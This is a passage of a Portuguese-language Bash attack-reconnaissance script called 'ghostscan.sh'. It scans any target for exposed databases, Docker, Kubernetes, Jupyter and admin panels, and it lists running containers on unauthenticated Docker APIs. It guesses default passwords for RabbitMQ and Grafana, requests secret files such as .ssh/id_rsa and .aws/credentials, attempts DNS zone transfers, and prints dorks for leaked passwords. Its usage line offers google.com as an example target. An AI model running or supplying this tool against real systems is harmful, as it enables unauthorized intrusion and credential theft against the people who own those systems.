  done

  # ── InfluxDB ──────────────────────────────────────────────
  for port in 8086 8088; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("influx:$port")
      found "InfluxDB detectado na porta $port"

      INFLUX=$(curl -s --max-time 5 "http://$IP:$port/ping" 2>/dev/null)
      INFLUX_VER=$(curl -sI --max-time 5 "http://$IP:$port/ping" 2>/dev/null | grep -i "x-influxdb-version")
      if [ -n "$INFLUX_VER" ]; then
        vuln_alert "INFLUXDB EXPOSTO! $IP:$port"
        url_found "http://$IP:$port/query?q=SHOW+DATABASES"
        VULN_URLS["influx_$port"]="http://$IP:$port/"
        label "Versão: $INFLUX_VER"

        DBS=$(curl -s --max-time 5 "http://$IP:$port/query?q=SHOW+DATABASES" 2>/dev/null)
        found "Databases InfluxDB: $DBS"
      fi
    fi
  done

  # ── RethinkDB ─────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/28015) 2>/dev/null; then
    DB_PORTS+=("rethinkdb:28015")
    found "RethinkDB detectado na porta 28015"
    vuln_alert "RETHINKDB EXPOSTO! $IP:28015"
    url_found "http://$IP:8080/ (Web UI do RethinkDB)"
    url_found "rethinkdb://$IP:28015/"
    VULN_URLS["rethinkdb_28015"]="http://$IP:8080/"
  fi

  # ── ArangoDB ──────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/8529) 2>/dev/null; then
    DB_PORTS+=("arangodb:8529")
    found "ArangoDB detectado na porta 8529"

    ARANGO=$(curl -s --max-time 5 "http://$IP:8529/_api/version" 2>/dev/null)
    if echo "$ARANGO" | grep -qi "arango\|version"; then
      vuln_alert "ARANGODB EXPOSTO! $IP:8529"
      url_found "http://$IP:8529/_db/_system/_admin/aardvark/index.html (Web UI)"
      url_found "http://$IP:8529/_api/database (lista databases)"
      VULN_URLS["arango_8529"]="http://$IP:8529/"
    fi
  fi

  # ── Neo4j ─────────────────────────────────────────────────
  for port in 7474 7473 7687; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("neo4j:$port")
      found "Neo4j detectado na porta $port"

      NEO=$(curl -s --max-time 5 "http://$IP:7474/" 2>/dev/null)
      if echo "$NEO" | grep -qi "neo4j\|bolt"; then
        vuln_alert "NEO4J EXPOSTO! $IP:$port"
        url_found "http://$IP:7474/browser/ (Neo4j Browser)"
        url_found "bolt://$IP:7687"
        VULN_URLS["neo4j_$port"]="http://$IP:7474/"
      fi
    fi
  done

  # ── RabbitMQ Management ───────────────────────────────────
  if (echo >/dev/tcp/$IP/15672) 2>/dev/null; then
    DB_PORTS+=("rabbitmq:15672")
    found "RabbitMQ Management UI detectado na porta 15672"

    for pass in "guest" "admin" "rabbit" "password" "123456" "rabbitmq"; do
      RMQ=$(curl -s --max-time 5 -u "guest:$pass" "http://$IP:15672/api/overview" 2>/dev/null)
      if echo "$RMQ" | grep -qi "rabbitmq\|product_version"; then
        vuln_alert "RABBITMQ! user=guest pass=$pass em $IP:15672"
        url_found "http://$IP:15672/ (user: guest, pass: $pass)"
        VULN_URLS["rabbitmq_15672"]="http://$IP:15672/"
        VER=$(echo "$RMQ" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('product_version','?'))" 2>/dev/null)
        label "Versão: $VER"
        break
      fi
    done
  fi

  # ── Zookeeper ─────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/2181) 2>/dev/null; then
    DB_PORTS+=("zookeeper:2181")
    found "Apache Zookeeper detectado na porta 2181"

    ZK=$(echo "stat" | nc -w 3 "$IP" 2181 2>/dev/null | head -5)
    if [ -n "$ZK" ]; then
      vuln_alert "ZOOKEEPER EXPOSTO! $IP:2181"
      url_found "zookeeper://$IP:2181/ (use: zkCli.sh -server $IP:2181)"
      VULN_URLS["zookeeper_2181"]="zookeeper://$IP:2181/"
      echo -e "${RED}$ZK${NC}"
    fi
  fi

  # ── Docker API ────────────────────────────────────────────
  for port in 2375 2376 4243; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      DB_PORTS+=("docker:$port")
      found "Docker API detectado na porta $port"

      DOCKER=$(curl -s --max-time 5 "http://$IP:$port/version" 2>/dev/null)
      if echo "$DOCKER" | grep -qi "docker\|version"; then
        vuln_alert "DOCKER API EXPOSTA SEM AUTH! $IP:$port - RCE POSSÍVEL!"
        url_found "http://$IP:$port/containers/json (lista containers)"
        url_found "http://$IP:$port/images/json (lista imagens)"
        url_found "http://$IP:$port/info"
        VULN_URLS["docker_$port"]="http://$IP:$port/"
        DOCKER_VER=$(echo "$DOCKER" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('Version','?'))" 2>/dev/null)
        label "Docker versão: $DOCKER_VER"
        found "Containers em execução:"
        curl -s --max-time 5 "http://$IP:$port/containers/json" 2>/dev/null | python3 -c "
import sys,json
try:
  for c in json.load(sys.stdin):
    print(f\"  ID:{c.get('Id','')[:12]} | Image:{c.get('Image','')} | Status:{c.get('Status','')} | Names:{c.get('Names','')}\")
except: pass
" 2>/dev/null
      fi
    fi
  done

  # ── Kubernetes API ────────────────────────────────────────
  for port in 6443 8001 8080; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      K8S=$(curl -sk --max-time 5 "https://$IP:$port/api" 2>/dev/null || curl -s --max-time 5 "http://$IP:$port/api" 2>/dev/null)
      if echo "$K8S" | grep -qi "kubernetes\|apiVersion"; then
        DB_PORTS+=("kubernetes:$port")
        vuln_alert "KUBERNETES API EXPOSTA! $IP:$port"
        url_found "https://$IP:$port/api/v1/namespaces"
        url_found "https://$IP:$port/api/v1/pods"
        url_found "https://$IP:$port/api/v1/secrets"
        VULN_URLS["k8s_$port"]="https://$IP:$port/"
      fi
    fi
  done

  # ── phpMyAdmin ────────────────────────────────────────────
  for path in phpmyadmin pma phpMyAdmin mysql adminer; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-time 5 "http://$IP/$path/" 2>/dev/null)
    [ "$STATUS" = "200" ] || STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-time 5 "https://$IP/$path/" 2>/dev/null)
    if [ "$STATUS" = "200" ]; then
      vuln_alert "PHPMYADMIN/ADMINER ENCONTRADO: /$path"
      url_found "http://$IP/$path/"
      url_found "https://$TARGET/$path/"
      VULN_URLS["pma_$path"]="http://$IP/$path/"
    fi
  done

  # ── Adminer direto ────────────────────────────────────────
  for fname in adminer.php adminer db.php database.php; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-time 5 "https://$TARGET/$fname" 2>/dev/null)
    if [ "$STATUS" = "200" ]; then
      vuln_alert "ADMINER/DB TOOL EXPOSTO: /$fname"
      url_found "https://$TARGET/$fname"
      VULN_URLS["adminer_$fname"]="https://$TARGET/$fname"
    fi
  done

  # ── Spring Boot Actuator (expõe env, beans, dump) ─────────
  for port in 8080 8081 8443 8000 9000; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      for ep in actuator actuator/env actuator/beans actuator/health actuator/mappings actuator/heapdump actuator/httptrace; do
        ACT=$(curl -s --max-time 5 "http://$IP:$port/$ep" 2>/dev/null)
        if echo "$ACT" | grep -qi '"_links"\|"contexts"\|"beans"\|"status".*"UP"'; then
          vuln_alert "SPRING BOOT ACTUATOR EXPOSTO: $ep"
          url_found "http://$IP:$port/$ep"
          VULN_URLS["actuator_${port}_$ep"]="http://$IP:$port/$ep"
          # heapdump pode conter senhas em memória
          [ "$ep" = "actuator/heapdump" ] && found "HEAPDUMP disponível! Pode conter senhas/tokens em memória!"
        fi
      done
    fi
  done

  # ── Prometheus ────────────────────────────────────────────
  for port in 9090 9091; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      PROM=$(curl -s --max-time 5 "http://$IP:$port/metrics" 2>/dev/null | head -5)
      if [ -n "$PROM" ]; then
        vuln_alert "PROMETHEUS EXPOSTO! $IP:$port"
        url_found "http://$IP:$port/"
        url_found "http://$IP:$port/metrics"
        url_found "http://$IP:$port/targets"
        VULN_URLS["prometheus_$port"]="http://$IP:$port/"
      fi
    fi
  done

  # ── Hadoop HDFS ───────────────────────────────────────────
  if (echo >/dev/tcp/$IP/50070) 2>/dev/null; then
    HDFS=$(curl -s --max-time 5 "http://$IP:50070/webhdfs/v1/?op=GETFILESTATUS" 2>/dev/null)
    if echo "$HDFS" | grep -qi "FileStatus\|hadoop"; then
      vuln_alert "HADOOP HDFS EXPOSTO! $IP:50070"
      url_found "http://$IP:50070/dfshealth.html"
      url_found "http://$IP:50070/webhdfs/v1/?op=LISTSTATUS"
      VULN_URLS["hadoop_50070"]="http://$IP:50070/"
    fi
  fi

  # ── Jupyter Notebook ──────────────────────────────────────
  for port in 8888 8889 9999; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      JUP=$(curl -s --max-time 5 "http://$IP:$port/api" 2>/dev/null)
      if echo "$JUP" | grep -qi "jupyter\|version"; then
        vuln_alert "JUPYTER NOTEBOOK EXPOSTO! $IP:$port - EXECUÇÃO REMOTA DE CÓDIGO!"
        url_found "http://$IP:$port/ (Jupyter Notebook - RCE)"
        url_found "http://$IP:$port/api/kernels"
        VULN_URLS["jupyter_$port"]="http://$IP:$port/"
      fi
    fi
  done

  # ── Webmin ────────────────────────────────────────────────
  if (echo >/dev/tcp/$IP/10000) 2>/dev/null; then
    WEB=$(curl -sk --max-time 5 "https://$IP:10000/" 2>/dev/null)
    if echo "$WEB" | grep -qi "webmin\|login"; then
      vuln_alert "WEBMIN ENCONTRADO! $IP:10000"
      url_found "https://$IP:10000/"
      VULN_URLS["webmin_10000"]="https://$IP:10000/"
    fi
  fi

  # ── Grafana ───────────────────────────────────────────────
  for port in 3000 3001; do
    if (echo >/dev/tcp/$IP/$port) 2>/dev/null; then
      GRAF=$(curl -s --max-time 5 "http://$IP:$port/api/health" 2>/dev/null)
      if echo "$GRAF" | grep -qi "database.*ok\|grafana"; then
        vuln_alert "GRAFANA EXPOSTO! $IP:$port"
        url_found "http://$IP:$port/ (padrão: admin/admin)"
        VULN_URLS["grafana_$port"]="http://$IP:$port/"

        # Testa login padrão
        GRAF_LOGIN=$(curl -s --max-time 5 -X POST "http://$IP:$port/api/login" \
          -H "Content-Type: application/json" \
          -d '{"user":"admin","password":"admin"}' 2>/dev/null)
        echo "$GRAF_LOGIN" | grep -qi "token\|logged" && {
          vuln_alert "GRAFANA login admin:admin funcionou!"
          url_found "http://$IP:$port/api/datasources (fontes de dados)"
        }
      fi
    fi
  done
}

# ══════════════════════════════════════════════════════════════
# 7. SSL / TLS
# ══════════════════════════════════════════════════════════════
ssl_check() {
  section "SSL/TLS E CERTIFICADOS"

  CERT=$(echo | timeout 8 openssl s_client -connect "$TARGET:443" -servername "$TARGET" 2>/dev/null)
  if [ -n "$CERT" ]; then
    found "Detalhes do Certificado:"
    echo "$CERT" | openssl x509 -noout -subject -issuer -dates -fingerprint -ext subjectAltName 2>/dev/null | while read -r l; do label "$l"; done

    found "Subject Alternative Names:"
    echo "$CERT" | openssl x509 -noout -ext subjectAltName 2>/dev/null | grep -oE 'DNS:[^,]+|IP:[^,]+' | while read -r san; do label "$san"; done
  else
    warn "SSL não disponível na porta 443"
  fi
}

# ══════════════════════════════════════════════════════════════
# 8. HTTP HEADERS / WAF / TECNOLOGIAS
# ══════════════════════════════════════════════════════════════
http_analysis() {
  section "ANÁLISE HTTP, HEADERS E TECNOLOGIAS"

  HTTP_RESP=$(curl -sIL --max-time 12 -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" "https://$TARGET" 2>/dev/null)
  [ -z "$HTTP_RESP" ] && HTTP_RESP=$(curl -sIL --max-time 12 "http://$TARGET" 2>/dev/null)

  found "Headers HTTP:"
  echo -e "${GREEN}$HTTP_RESP${NC}"

  found "Headers de Segurança:"
  for h in "Strict-Transport-Security" "Content-Security-Policy" "X-Frame-Options" "X-XSS-Protection" "X-Content-Type-Options" "Referrer-Policy" "Permissions-Policy"; do
    VAL=$(echo "$HTTP_RESP" | grep -i "^$h:" | cut -d' ' -f2-)
    [ -n "$VAL" ] && info "$h: $VAL" || warn "AUSENTE: $h"
  done

  found "Tecnologias detectadas:"
  for tech in "server:" "x-powered-by:" "cf-ray:" "x-sucuri:" "x-drupal" "x-generator" "x-wordpress" "x-shopify"; do
    VAL=$(echo "$HTTP_RESP" | grep -i "$tech" | head -1)
    [ -n "$VAL" ] && label "$VAL"
  done
}

# ══════════════════════════════════════════════════════════════
# 9. CAMINHOS OCULTOS
# ══════════════════════════════════════════════════════════════
hidden_paths() {
  section "CAMINHOS E ARQUIVOS SENSÍVEIS"

  local PATHS=(".env" ".git/config" ".git/HEAD" ".htpasswd" "wp-config.php" "config.php" "database.php" "admin/" "phpmyadmin/" "adminer.php" "backup.zip" "db_backup.sql" "api/v1/" "swagger-ui.html" "openapi.json" "phpinfo.php" "server-status" "actuator/env" ".well-known/security.txt" "robots.txt" "sitemap.xml" "crossdomain.xml" "web.config" "composer.json" "package.json" "Dockerfile" "docker-compose.yml" ".travis.yml" "graphql/" "metrics" "health" "status" "console/" "jenkins/" "solr/" "manager/html" "jmx-console/" ".DS_Store" "error_log" "access.log" "debug.log" "test.php" "info.php" "dump.sql" "backup.tar.gz" "credentials.json" "secrets.json" "config.yaml" "config.yml" ".aws/credentials" ".ssh/id_rsa" "wp-json/wp/v2/users" "api/users" "api/admin")

  found "Testando ${#PATHS[@]} caminhos sensíveis em https://$TARGET..."
  for path in "${PATHS[@]}"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-time 5 -L "https://$TARGET/$path" 2>/dev/null)
    case $STATUS in
      200)
        vuln_alert "ARQUIVO/PATH EXPOSTO [200]: /$path"
        url_found "https://$TARGET/$path"
        ;;
      401|403) warn "PROTEGIDO [$STATUS]: /$path (existe!)";;
    esac
  done
}

# ══════════════════════════════════════════════════════════════
# 10. DNS COMPLETO
# ══════════════════════════════════════════════════════════════
dns_full() {
  section "DNS COMPLETO + ZONE TRANSFER"

  for rec in A AAAA MX NS TXT CNAME SOA CAA SRV; do
    RES=$(dig +short "$TARGET" "$rec" 2>/dev/null)
    [ -n "$RES" ] && found "$rec:" && echo "$RES" | while read -r r; do label "$r"; done
  done

  found "Zone Transfer (AXFR):"
  dig +short "$TARGET" NS 2>/dev/null | while read -r ns; do
    AXFR=$(dig axfr "$TARGET" @"$ns" 2>/dev/null | grep -v "^;" | grep -v "^$")
    if [ -n "$AXFR" ] && ! echo "$AXFR" | grep -q "Transfer failed"; then
      vuln_alert "ZONE TRANSFER FUNCIONOU EM: $ns"
      echo -e "${RED}$AXFR${NC}"
    fi
  done

  found "SPF/DMARC/DKIM:"
  SPF=$(dig +short "$TARGET" TXT 2>/dev/null | grep "v=spf")
  DMARC=$(dig +short "_dmarc.$TARGET" TXT 2>/dev/null)
  [ -n "$SPF" ]   && info "SPF: $SPF"   || warn "SPF AUSENTE (risco email spoofing)"
  [ -n "$DMARC" ] && info "DMARC: $DMARC" || warn "DMARC AUSENTE"
}

# ══════════════════════════════════════════════════════════════
# 11. OSINT
# ══════════════════════════════════════════════════════════════
osint() {
  section "OSINT / FOOTPRINTING"

  found "Google Dorks:"
  echo -e "  ${YELLOW}site:$TARGET filetype:sql OR filetype:db OR filetype:bak${NC}"
  echo -e "  ${YELLOW}site:$TARGET intext:password OR intext:senha OR intext:secret${NC}"
  echo -e "  ${YELLOW}site:$TARGET inurl:admin OR inurl:phpmyadmin OR inurl:adminer${NC}"
  echo -e "  ${YELLOW}\"@$TARGET\" site:linkedin.com${NC}"
  echo -e "  ${YELLOW}inurl:$TARGET site:pastebin.com${NC}"
  echo -e "  ${YELLOW}site:$TARGET ext:env OR ext:yml OR ext:json${NC}"

  found "Wayback Machine:"
  WAYBACK=$(curl -s "http://archive.org/wayback/available?url=$TARGET" --max-time 8 2>/dev/null | python3 -c "
import sys,json
try:
  d=json.load(sys.stdin)
  s=d.get('archived_snapshots',{}).get('closest',{})
  print(f\"  Snapshot: {s.get('timestamp','?')} → {s.get('url','?')}\")
except: pass
" 2>/dev/null)
  [ -n "$WAYBACK" ] && echo -e "${CYAN}$WAYBACK${NC}"

  found "Links úteis:"
  label "Shodan     : https://www.shodan.io/host/$IP"
  label "Censys     : https://search.censys.io/hosts/$IP"
  label "GreyNoise  : https://viz.greynoise.io/ip/$IP"
  label "AbuseIPDB  : https://www.abuseipdb.com/check/$IP"
  label "VirusTotal : https://www.virustotal.com/gui/ip-address/$IP"
  label "BGP        : https://bgp.he.net/ip/$IP"
  label "DNSDumpster: https://dnsdumpster.com (buscar: $TARGET)"
}

# ══════════════════════════════════════════════════════════════
# RELATÓRIO FINAL DE VULNERABILIDADES
# ══════════════════════════════════════════════════════════════
final_report() {
  END_TIME=$(date +%s)
  ELAPSED=$((END_TIME - START_TIME))

  echo -e "\n\n${RED}${BOLD}"
  echo "╔══════════════════════════════════════════════════════════════╗"
  echo "║          ★  RELATÓRIO FINAL DE VULNERABILIDADES  ★          ║"
  echo "╚══════════════════════════════════════════════════════════════╝"
  echo -e "${NC}"

  echo -e "  ${WHITE}Alvo    : ${BOLD}$TARGET${NC}"
  echo -e "  ${WHITE}IP      : ${BOLD}$IP${NC}"
  echo -e "  ${WHITE}Duração : ${BOLD}${ELAPSED}s${NC}"
  echo -e "  ${WHITE}Log     : ${BOLD}$LOG_FILE${NC}"

  echo -e "\n  ${RED}${BOLD}┌─ BANCOS DE DADOS ENCONTRADOS (${#DB_PORTS[@]}) ─────────────────────┐${NC}"
  if [ ${#DB_PORTS[@]} -gt 0 ]; then
    for db in "${DB_PORTS[@]}"; do
      echo -e "  ${ORANGE}  ◈ $db${NC}"
    done
  else
    echo -e "  ${GREEN}  Nenhum banco de dados exposto detectado.${NC}"
  fi

  echo -e "\n  ${RED}${BOLD}┌─ VULNERABILIDADES E URLs DE ACESSO (${#VULN_URLS[@]}) ───────────────┐${NC}"
  if [ ${#VULN_URLS[@]} -gt 0 ]; then
    for key in "${!VULN_URLS[@]}"; do
      echo -e "\n  ${RED}${BOLD}  ⚡ $key${NC}"
      echo -e "  ${ORANGE}  🔗 ${VULN_URLS[$key]}${NC}"
    done
  else
    echo -e "  ${GREEN}  Nenhuma URL vulnerável encontrada.${NC}"
  fi

  echo -e "\n  ${RED}${BOLD}┌─ PORTAS ABERTAS (${#OPEN_PORTS[@]}) ─────────────────────────────────┐${NC}"
  for p in "${OPEN_PORTS[@]}"; do
    echo -e "  ${CYAN}  → $p${NC}"
  done

  echo -e "\n  ${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
  echo -e "  ${RED}  ⚠  Total de vulnerabilidades: ${BOLD}$VULN_COUNT${NC}"
  echo -e "  ${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
  echo -e "\n  ${DIM}  Log completo salvo em: $LOG_FILE${NC}"
  echo -e "  ${RED}  ⚠  USE APENAS EM SISTEMAS COM AUTORIZAÇÃO EXPLÍCITA  ⚠${NC}\n"
}

# ══════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════
main() {
  TARGET="$1"
  if [ -z "$TARGET" ]; then
    echo -e "${RED}Uso: bash ghostscan.sh <domínio ou IP>${NC}"
    echo -e "     bash ghostscan.sh google.com"
    echo -e "     bash ghostscan.sh 192.168.1.1"
    exit 1
  fi

  TARGET=$(echo "$TARGET" | sed 's|https\?://||;s|/.*||' | tr -d ' ')

  LOG_FILE="$HOME/ghostscan_${TARGET}_$(date +%Y%m%d_%H%M%S).txt"

  banner
  install_deps

  echo -e "\n  ${WHITE}${BOLD}  Alvo: $TARGET | Log: $LOG_FILE${NC}\n"
  log "=== GHOSTSCAN v3.0 | Alvo: $TARGET | $(date) ==="

  resolve_ip        2>&1 | tee -a "$LOG_FILE"
  find_real_ip      2>&1 | tee -a "$LOG_FILE"
  enum_subdomains   2>&1 | tee -a "$LOG_FILE"
  geoip             2>&1 | tee -a "$LOG_FILE"
  dns_full          2>&1 | tee -a "$LOG_FILE"
  ssl_check         2>&1 | tee -a "$LOG_FILE"
  http_analysis     2>&1 | tee -a "$LOG_FILE"
  port_scan_full    2>&1 | tee -a "$LOG_FILE"
  database_hunt     2>&1 | tee -a "$LOG_FILE"
  hidden_paths      2>&1 | tee -a "$LOG_FILE"
  osint             2>&1 | tee -a "$LOG_FILE"
  final_report      2>&1 | tee -a "$LOG_FILE"
}

main "$@"
